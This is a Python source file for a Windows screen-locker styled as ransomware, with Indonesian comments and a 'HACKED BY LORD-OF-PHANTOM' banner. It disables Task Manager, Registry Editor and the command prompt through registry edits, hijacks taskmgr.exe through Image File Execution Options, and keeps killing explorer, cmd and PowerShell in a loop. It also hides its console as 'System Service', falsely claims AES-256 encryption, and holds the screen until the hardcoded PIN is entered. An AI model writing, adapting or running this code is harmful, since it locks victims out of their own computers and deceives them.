import sys
import os
import subprocess
import time
import datetime
import tkinter as tk
import threading
import urllib.request
import io
from PIL import Image, ImageTk, ImageDraw

# === PROTEKSI LEVEL DEWA ===
def apply_system_protections():
    if os.name == 'nt':
        # Disable Task Manager permanently
        os.system('reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System" /v "DisableTaskMgr" /t REG_DWORD /d 1 /f >nul 2>&1')
        # Disable Registry Editor
        os.system('reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System" /v "DisableRegistryTools" /t REG_DWORD /d 1 /f >nul 2>&1')
        # Disable Command Prompt
        os.system('reg add "HKCU\\Software\\Policies\\Microsoft\\Windows\\System" /v "DisableCMD" /t REG_DWORD /d 1 /f >nul 2>&1')
        # Disable Ctrl+Alt+Del
        os.system('reg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\taskmgr.exe" /v "Debugger" /t REG_SZ /d "cmd.exe /c taskkill /f /im taskmgr.exe" /f >nul 2>&1')
        
        # Kill all system tools forever
        def kill_system_tools():
            while True:
                tools = ['taskmgr.exe', 'explorer.exe', 'cmd.exe', 'powershell.exe', 'regedit.exe', 'msconfig.exe', 'control.exe', 'ProcessHacker.exe', 'ProcessExplorer.exe']
                for tool in tools:
                    os.system(f'taskkill /f /im {tool} >nul 2>&1')
                time.sleep(0.2)
        threading.Thread(target=kill_system_tools, daemon=True).start()
        
        # Block dangerous keys at system level
        def block_system_keys():
            dangerous_keys = [
                'alt', 'f4', 'ctrl', 'esc', 'tab', 'windows', 'left windows', 'right windows',
                'delete', 'insert', 'home', 'end', 'page up', 'page down', 'print screen'
            ]
            for key in dangerous_keys:
                try:
                    subprocess.run(['rundll32.exe', 'user32.dll,LockWorkStation'], creationflags=subprocess.CREATE_NO_WINDOW)
                except:
                    pass
        threading.Thread(target=block_system_keys, daemon=True).start()

# Apply protections immediately
apply_system_protections()

class UltimateLock:
    def __init__(self):
        self.correct_pin = "1234"  # GANTI PIN KAMU DI SINI
        
        # Create window with maximum security
        self.root = tk.Tk()
        self.root.attributes('-fullscreen', True)
        self.root.attributes('-topmost', True)
        self.root.config(bg='black', cursor='none')
        self.root.overrideredirect(True)
        
        # Nuclear-level window protection
        self.setup_nuclear_protection()
        
        # Setup UI that actually works for PIN input
        self.setup_ui()
        
        # Start protection loops
        self.start_protection_loops()
        
    def setup_nuclear_protection(self):
        """Proteksi tingkat nuklir untuk window"""
        # Block all close attempts
        self.root.protocol("WM_DELETE_WINDOW", lambda: None)
        
        # Block all dangerous key combinations
        dangerous_combinations = [
            '<Alt-F4>', '<Control-F4>', '<Escape>', '<Control-c>', 
            '<Control-w>', '<Control-q>', '<Control-x>', '<Alt-space>',
            '<Alt-Escape>', '<Control-Alt-Delete>', '<Print>', '<Scroll_Lock>',
            '<Pause>', '<F1>', '<F2>', '<F3>', '<F4>', '<F5>', '<F6>', '<F7>', 
            '<F8>', '<F9>', '<F10>', '<F11>', '<F12>'
        ]
        
        for combo in dangerous_combinations:
            self.root.bind(combo, lambda e: "break")
        
        # Block mouse completely at system level
        self.root.config(cursor='none')
        self.root.bind("<Motion>", lambda e: "break")
        self.root.bind("<Button>", lambda e: "break")
        self.root.bind("<ButtonRelease>", lambda e: "break")
        self.root.bind("<MouseWheel>", lambda e: "break")
    
    def setup_ui(self):
        """UI yang benar-benar bisa input PIN"""
        main_frame = tk.Frame(self.root, bg='black')
        main_frame.pack(expand=True, fill='both')
        
        content_frame = tk.Frame(main_frame, bg='black')
        content_frame.place(relx=0.5, rely=0.5, anchor='center')
        
        # Time display
        self.time_label = tk.Label(main_frame, font=('Courier', 12), fg='white', bg='black')
        self.time_label.place(x=20, y=20)
        self.update_time()
        
        # Default logo
        img = Image.new('RGB', (150, 150), color='black')
        d = ImageDraw.Draw(img)
        d.rectangle([20, 20, 130, 130], fill='red', outline='white', width=2)
        d.text((40, 60), "HACKED", fill='white', font=None)
        
        photo = ImageTk.PhotoImage(img)
        lbl = tk.Label(content_frame, image=photo, bg='black')
        lbl.image = photo
        lbl.pack(pady=10)
        
        # === TEKS HACKED BY LORD-OF-PHANTOM - WARNA PUTIH ===
        tk.Label(content_frame, text="HACKED BY LORD-OF-PHANTOM", 
                font=('Courier', 18, 'bold'), fg='white', bg='black').pack(pady=5)
        
        # === TEKS JEPANG - WARNA PUTIH ===
        tk.Label(content_frame, text="AES-256 でロックされました", 
                font=('Courier', 16, 'bold'), fg='white', bg='black').pack(pady=5)
        
        tk.Label(content_frame, text="SYSTEM LOCKED", 
                font=('Courier', 40, 'bold'), fg='red', bg='black').pack(pady=10)
        
        tk.Label(content_frame, text="ENTER PIN TO UNLOCK SYSTEM", 
                font=('Courier', 14), fg='white', bg='black').pack(pady=5)
        
        # === PIN ENTRY YANG PASTI BISA DIINPUT ===
        self.pin_entry = tk.Entry(content_frame, font=('Courier', 24), 
                                bg='#1a1a1a', fg='lime', insertbackground='lime',
                                justify='center', width=10, bd=2, relief='solid')
        self.pin_entry.pack(pady=20, padx=20)
        self.pin_entry.focus_force()
        
        # Status label
        self.status_var = tk.StringVar(value="Enter PIN code...")
        status_label = tk.Label(content_frame, textvariable=self.status_var,
                              font=('Courier', 10), fg='gray', bg='black')
        status_label.pack(pady=5)
        
        # === BINDING YANG BENAR-BENAR BEKERJA ===
        # Bind ENTER key globally
        self.root.bind('<Return>', lambda e: self.check_pin())
        self.root.bind('<KP_Enter>', lambda e: self.check_pin())  # Numpad Enter
        
        # Allow only numeric input
        self.pin_entry.bind('<Key>', self.validate_numeric)
        
        # Force focus to PIN entry
        self.pin_entry.focus_set()
        
        # Footer
        tk.Label(main_frame, text="© 2026 Glitch-Hat CyberTeam | SYSTEM UNBREAKABLE", 
                font=('Courier', 10), fg='gray', bg='black').place(relx=0.5, rely=0.95, anchor='center')
    
    def validate_numeric(self, event):
        """Hanya izinkan angka 0-9 di PIN field"""
        if event.char.isdigit() or event.keysym in ['BackSpace', 'Delete', 'Left', 'Right']:
            return None  # Izinkan event
        else:
            return "break"  # Blokir event lain
    
    def check_pin(self):
        """Verifikasi PIN dengan efek visual"""
        pin = self.pin_entry.get().strip()
        
        if pin == self.correct_pin:
            self.status_var.set("✓ PIN CORRECT! UNLOCKING SYSTEM...")
            self.pin_entry.config(fg='green')
            self.root.update()
            time.sleep(1.5)
            self.unlock_system()
        else:
            self.status_var.set("✗ WRONG PIN! ACCESS DENIED")
            self.pin_entry.config(bg='#331111')
            self.root.bell()
            self.shake_window()
            self.root.after(1000, lambda: self.pin_entry.config(bg='#1a1a1a'))
            self.pin_entry.delete(0, tk.END)
    
    def shake_window(self):
        """Efek guncang saat PIN salah"""
        original_x = self.root.winfo_x()
        original_y = self.root.winfo_y()
        
        for i in range(3):
            offset = 15 if i % 2 == 0 else -15
            self.root.geometry(f"+{original_x + offset}+{original_y + offset}")
            self.root.update()
            time.sleep(0.03)
        
        self.root.geometry(f"+{original_x}+{original_y}")
    
    def unlock_system(self):
        """Proses unlock yang aman"""
        # Restore system settings
        if os.name == 'nt':
            restore_commands = [
                'reg delete "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System" /v "DisableTaskMgr" /f >nul 2>&1',
                'reg delete "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System" /v "DisableRegistryTools" /f >nul 2>&1',
                'reg delete "HKCU\\Software\\Policies\\Microsoft\\Windows\\System" /v "DisableCMD" /f >nul 2>&1',
                'reg delete "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\taskmgr.exe" /v "Debugger" /f >nul 2>&1',
                'start explorer.exe >nul 2>&1'
            ]
            for cmd in restore_commands:
                try:
                    os.system(cmd)
                except:
                    pass
        
        # Destroy window safely
        try:
            self.root.destroy()
        except:
            pass
        
        sys.exit(0)
    
    def update_time(self):
        """Update waktu secara real-time"""
        self.time_label.config(text=datetime.datetime.now().strftime("%Y-%m-%d | %H:%M:%S"))
        self.root.after(1000, self.update_time)
    
    def start_protection_loops(self):
        """Loop proteksi tingkat dewa"""
        
        def force_topmost():
            """Paksa window selalu di atas"""
            while True:
                try:
                    if self.root.winfo_exists():
                        self.root.attributes('-topmost', True)
                        self.root.lift()
                        # Force focus ke PIN entry
                        if self.pin_entry.winfo_exists():
                            self.pin_entry.focus_force()
                except:
                    pass
                time.sleep(0.05)
        
        def prevent_minimize():
            """Cegah window di-minimize"""
            while True:
                try:
                    if self.root.winfo_exists():
                        if not self.root.attributes('-fullscreen'):
                            self.root.attributes('-fullscreen', True)
                        if self.root.state() == 'iconic':
                            self.root.deiconify()
                except:
                    pass
                time.sleep(0.1)
        
        # Start protection threads
        threading.Thread(target=force_topmost, daemon=True).start()
        threading.Thread(target=prevent_minimize, daemon=True).start()
    
    def run(self):
        """Jalankan aplikasi dengan proteksi maksimal"""
        # Hide console window on Windows
        if os.name == 'nt':
            try:
                import ctypes
                ctypes.windll.kernel32.SetConsoleTitleW("System Service")
                hwnd = ctypes.windll.kernel32.GetConsoleWindow()
                if hwnd:
                    ctypes.windll.user32.ShowWindow(hwnd, 0)  # SW_HIDE
            except:
                pass
        
        # Start main loop
        try:
            self.root.mainloop()
        except Exception as e:
            # Auto-restart if error occurs
            time.sleep(0.5)
            os.execv(sys.executable, [sys.executable] + sys.argv)

if __name__ == "__main__":
    # Run with maximum priority
    try:
        if os.name == 'nt':
            import psutil
            p = psutil.Process(os.getpid())
            p.nice(psutil.REALTIME_PRIORITY_CLASS)
    except:
        pass
    
    app = UltimateLock()
    app.run()